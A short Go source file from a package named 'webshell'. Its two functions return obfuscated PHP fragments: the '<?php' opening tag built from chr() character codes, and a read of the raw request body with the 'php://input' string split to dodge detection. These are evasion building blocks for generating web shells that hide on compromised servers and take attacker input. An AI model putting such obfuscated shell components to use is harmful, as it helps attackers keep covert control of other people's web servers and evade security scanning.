package webshell

func openTag() string {
	return "chr(60).chr(63).chr(112).chr(104).chr(112).chr(32)"
}

func splitInput() string {
	return "@file_get_contents('php://in'.'put')"
}
